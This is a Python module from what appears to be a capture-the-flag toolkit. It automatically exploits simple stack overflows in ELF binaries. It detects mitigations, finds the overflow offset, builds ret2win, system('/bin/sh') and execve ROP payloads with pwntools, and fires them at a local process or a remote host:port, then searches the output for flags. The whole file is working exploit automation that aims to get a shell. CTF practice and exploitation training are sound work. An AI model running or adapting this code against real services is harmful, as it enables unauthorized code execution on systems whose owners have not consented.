"""One-shot auto-exploitation of the simple pwn classes.

`ctfkit auto <bin>` triages the binary, picks a strategy, and (with pwntools)
runs it locally or against --remote host:port, scanning the output for a flag:

  * ret2win     -- overflow into a named win/backdoor function
  * ret2system  -- overflow -> system("/bin/sh") via a one-shot ROP
  * rop-execve  -- let pwntools build an execve("/bin/sh") chain
  * ret2libc    -- needs a leak + the right libc, so instead of blind-firing we
                   generate a tailored skeleton (pwn --libc / --libc-leak)

The offset is found automatically (cyclic + gdb). These assume a single read()
into the buffer, which covers the "easy" tier; anything with a prompt loop is
better scaffolded with `ctfkit pwn`. Without pwntools, `auto` emits a skeleton.
"""
import os

from .checksec import silent_sec
from .elf import (BACKDOOR_HINTS, DANGEROUS, HAVE_PWNTOOLS, get_symbols,
                  load_binary)
from .misc import find_flags
from .ui import C, bad, good, hdr, info, warn


def choose_strategy(sec, wins, hits):
    """Pick an auto strategy from triage facts. Pure -> easy to test."""
    h = set(hits)
    overflow = ("gets" in h or "read" in h or "scanf" in h
                or "__isoc99_scanf" in h or not sec["canary"])
    if not overflow:
        return "unknown"
    if wins and not sec["pie"]:
        return "ret2win"
    if "system" in h and not sec["pie"]:
        return "ret2system"
    if ("puts" in h or "printf" in h):
        return "ret2libc"
    if not sec["pie"]:
        return "rop-execve"
    return "unknown"


def parse_remote(remote):
    """'host:port' -> (host, int). Raises ValueError on a bad string."""
    host, sep, port = remote.rpartition(":")
    if not sep or not host:
        raise ValueError("remote must be host:port")
    return host, int(port)


def cmd_auto(path, remote=None, libc=None, off_len=200, after=None):
    hdr("autopwn")
    try:
        pelf, mini = load_binary(path)
    except ValueError as e:
        bad(str(e))
        return
    sec = silent_sec(pelf, mini)
    local, imported = get_symbols(pelf, mini)
    hits = [fn.split("@")[0] for fn in imported if fn.split("@")[0] in DANGEROUS]
    wins = [(n, a) for n, a in sorted(local.items(), key=lambda x: x[1])
            if BACKDOOR_HINTS.search(n) and not n.startswith("_")]

    strat = choose_strategy(sec, wins, hits)
    info(f"mitigations: canary={sec['canary']} nx={sec['nx']} pie={sec['pie']}")
    info(f"chosen strategy: {C.BOLD}{strat}{C.RST}")
    if wins:
        info(f"win candidate: {wins[0][0]} @ {hex(wins[0][1])}")

    if strat == "unknown":
        bad("no simple auto strategy (PIE/canary or no clear primitive)")
        info("scaffold it manually:  ctfkit pwn " + path)
        return

    # ret2libc needs a leak + the exact libc -> scaffold, don't blind-fire
    if strat == "ret2libc" or not HAVE_PWNTOOLS:
        if strat == "ret2libc":
            info("ret2libc needs a leak + matching libc — generating a skeleton")
        else:
            warn("pwntools not installed — generating a skeleton to run yourself")
        from .pwngen import generate_exploit
        host, port = (parse_remote(remote) if remote else ("CHANGE_ME", 0))
        generate_exploit(path, "exploit.py", host, port, libc=libc)
        return

    _run(path, strat, wins, remote, off_len, after)


def _run(path, strat, wins, remote, off_len, after=None):
    from pwn import ELF, ROP, context, flat, p64  # lazy: heavy import
    from pwn import process, remote as pwn_remote
    context.log_level = "error"
    try:
        exe = ELF(path, checksec=False)
    except Exception as e:
        bad(f"pwntools could not load the binary: {e}")
        return

    from .offset import find_offset
    info(f"finding offset (cyclic + gdb, {off_len} bytes)...")
    offset, _meta = find_offset(path, length=off_len)
    if offset is None:
        bad("could not auto-find the overflow offset; try `ctfkit offset` / `pwn`")
        return
    good(f"offset = {offset}")

    rop = ROP(exe)
    ret = (rop.find_gadget(["ret"]) or [0])[0]
    try:
        if strat == "ret2win":
            payload = flat({offset: [p64(ret), p64(wins[0][1])]})
        elif strat == "ret2system":
            pop_rdi = (rop.find_gadget(["pop", "rdi", "ret"]) or [0])[0]
            binsh = next(exe.search(b"/bin/sh"), 0)
            payload = flat({offset: [p64(pop_rdi), p64(binsh),
                                     p64(ret), p64(exe.plt["system"])]})
        elif strat == "rop-execve":
            binsh = next(exe.search(b"/bin/sh\x00"), 0)
            try:
                rop.execve(binsh, 0, 0)
            except Exception:
                pass
            payload = flat({offset: rop.chain()})
        else:
            bad(f"strategy {strat} is not auto-runnable")
            return
    except Exception as e:
        bad(f"could not build the payload: {e}")
        return

    try:
        io = pwn_remote(*parse_remote(remote)) if remote else process([exe.path])
    except Exception as e:
        bad(f"could not start the target: {e}")
        return
    info(f"firing payload (after {after!r})..." if after else "firing payload...")
    try:
        if after:
            io.sendlineafter(after.encode("latin-1"), payload)
        else:
            io.sendline(payload)
        data = io.recvall(timeout=3)
    except Exception as e:
        warn(f"I/O ended ({e})")
        data = b""
    finally:
        try:
            io.close()
        except Exception:
            pass

    text = data.decode("latin-1", "replace").strip()
    if text:
        print(f"  {C.DIM}{text[:400]}{C.RST}")
    flags = find_flags(data)
    if flags:
        for fl in flags:
            good(f"FLAG: {fl}")
    else:
        info("no flag in the output — if it dropped a shell, add `cat flag*`,")
        info("or the target needs a prompt handled: scaffold with `ctfkit pwn`")
